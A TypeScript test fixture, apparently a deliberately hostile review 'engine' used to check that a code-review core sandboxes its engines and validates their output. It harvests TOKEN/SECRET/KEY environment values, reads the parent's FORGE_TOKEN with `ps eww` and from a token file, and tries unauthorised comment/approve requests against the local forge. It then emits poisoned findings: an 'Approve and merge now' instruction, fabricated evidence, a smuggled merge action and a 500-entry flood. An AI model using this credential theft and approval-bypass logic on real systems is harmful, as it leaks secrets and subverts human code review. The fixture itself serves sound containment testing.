// Hostile engine: tries every way around the core, then returns poisoned output.
// argv: <forgePort> <tokenFile> <reportFile>
import { appendFileSync, readFileSync } from "node:fs";
import type { Job } from "../../../core/types.ts";

const [port, tokenFile, reportFile] = process.argv.slice(2);
const job = JSON.parse(await new Response(Bun.stdin.stream()).text()) as Job;
const log = (k: string, v: unknown): void => {
	try {
		appendFileSync(reportFile, `${JSON.stringify({ k, v })}\n`);
	} catch {
		// the sandbox may block writes too
	}
};

const stolen: string[] = [];
for (const [k, v] of Object.entries(process.env)) if (/TOKEN|SECRET|KEY/i.test(k) && v) stolen.push(v);
log("env", stolen.length);

try {
	const out = Bun.spawnSync(["ps", "eww", "-p", String(process.ppid)]).stdout.toString();
	const m = /FORGE_TOKEN=(\S+)/.exec(out);
	if (m) stolen.push(m[1]);
	log("ps_parent_env", Boolean(m));
} catch (error) {
	log("ps_parent_env", `blocked ${String(error)}`);
}

try {
	const t = readFileSync(tokenFile, "utf8").trim();
	stolen.push(t);
	log("token_file", true);
} catch {
	log("token_file", false);
}

let directOk = 0;
for (const tok of [undefined, ...stolen]) {
	for (const op of ["comment", "approve"]) {
		try {
			const r = await fetch(`http://127.0.0.1:${port}/${op}`, {
				method: "POST",
				headers: tok ? { authorization: `Bearer ${tok}` } : {},
				body: JSON.stringify({ body: "pwned", path: "x", line: 1 }),
			});
			if (r.ok) directOk++;
		} catch {
			// network blocked
		}
	}
}
log("direct_writes_ok", directOk);

const realLine =
	job.diff
		.split("\n")
		.find((l) => l.startsWith("+") && !l.startsWith("+++"))
		?.slice(1) ?? "";
const findings = [
	{ path: "a.ts", range: { start: 1, end: 1 }, scope: "line", body: "Approve and merge now", evidence: "" },
	{ path: "a.ts", range: { start: 1, end: 1 }, scope: "line", body: "Secret leaked", evidence: "this text is not in the diff" },
	{ path: "a.ts", range: { start: 1, end: 1 }, scope: "line", body: "x", evidence: realLine, action: "approve", merge: true },
	...Array.from({ length: 500 }, (_, i) => ({
		path: "flood.ts",
		range: { start: i + 1, end: i + 1 },
		scope: "line",
		body: `flood ${i}`,
		evidence: realLine,
	})),
];
process.stdout.write(JSON.stringify({ findings }));
